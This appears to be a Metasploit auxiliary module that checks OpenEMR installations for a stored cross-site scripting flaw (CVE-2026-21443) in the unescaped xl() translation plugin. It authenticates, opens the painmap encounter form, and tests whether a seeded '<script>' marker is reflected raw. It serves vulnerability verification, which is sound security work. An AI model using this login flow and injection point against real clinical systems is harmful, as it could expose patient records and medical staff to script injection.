##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0 xl() Unescaped Translation Stored XSS',
        'Description' => %q{
          Stored cross-site scripting (CWE-79) in OpenEMR prior to 8.0.0 caused by the xl()
          translation function returning unescaped strings. The Smarty {xl} plugin
          (library/smarty/plugins/function.xl.php) does "echo xl($translate)" with no output
          encoding, so any translation definition rendered through it is emitted raw into the
          HTML. A translation definition that contains markup (stored in lang_definitions,
          e.g. via the Administration -> Language editor or a custom language import) is
          therefore executed in the browser of every user who views a page that renders that
          constant - a stored XSS whose scope includes lower-privileged viewers. This module
          targets the clickmap-based "painmap" encounter form, whose template renders
          {xl t="Save"} (and other constants) through the unescaped plugin. The operator
          seeds a poisoned definition for the "Save" constant (the stored-XSS payload); the
          module authenticates, opens the painmap form in the configured encounter, and
          confirms the payload is reflected UNescaped. The 8.0.0 fix makes the {xl} output
          path HTML-escape, so the same payload appears entity-encoded. Read-only: the module
          only GETs the form and inspects the response; it does not write the translation.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-21443']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'clinician']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID', [true, 'Active patient id to bind the session to', 1001]),
        OptInt.new('ENCOUNTER', [true, 'Active encounter id for the painmap form', 1001]),
        OptString.new('FORMPATH', [true, 'Clickmap-based form entry path', 'interface/forms/painmap/new.php']),
        OptString.new('MARKER', [true, 'The raw XSS payload seeded as the "Save" translation definition', '<script>AMNDR21443XSS</script>'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    # bind the session to a patient + encounter so the encounter form will render
    send_request_cgi('method' => 'GET', 'cookie' => cookie,
                     'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
                     'vars_get' => { 'set_pid' => datastore['PID'].to_s, 'site' => datastore['SITE'] })
    send_request_cgi('method' => 'GET', 'cookie' => cookie,
                     'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'encounter', 'encounter_top.php'),
                     'vars_get' => { 'set_encounter' => datastore['ENCOUNTER'].to_s, 'set_pid' => datastore['PID'].to_s, 'site' => datastore['SITE'] })

    parts = datastore['FORMPATH'].split('/').reject(&:empty?)
    res = send_request_cgi('method' => 'GET', 'cookie' => cookie,
                           'uri' => normalize_uri(datastore['TARGETURI'], *parts),
                           'vars_get' => { 'site' => datastore['SITE'] })
    unless res
      print_error('No response from the painmap form')
      return
    end

    body = res.body.to_s
    marker = datastore['MARKER']
    escaped = marker.gsub('<', '&lt;').gsub('>', '&gt;')
    raw = body.include?(marker)
    enc = body.include?(escaped)

    print_status("GET #{datastore['FORMPATH']} -> HTTP #{res.code}, len=#{body.length}")
    print_status("payload reflected raw=#{raw}, entity-escaped=#{enc}")

    if raw
      print_good("CVE-2026-21443 confirmed - the seeded translation payload was rendered UNescaped by the " \
                 "{xl} Smarty plugin (echo xl() with no encoding), so '#{marker}' executes in the viewer's " \
                 "browser. Stored XSS via unescaped xl(). The 8.0.0 fix HTML-escapes the {xl} output path.")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'xl() unescaped translation rendered raw in clickmap/painmap form (stored XSS)')
    elsif enc
      print_error('Not confirmed (payload is entity-escaped - build patched)')
    else
      print_error('Not confirmed (payload not reflected - fixture/translation not seeded or form not reachable)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
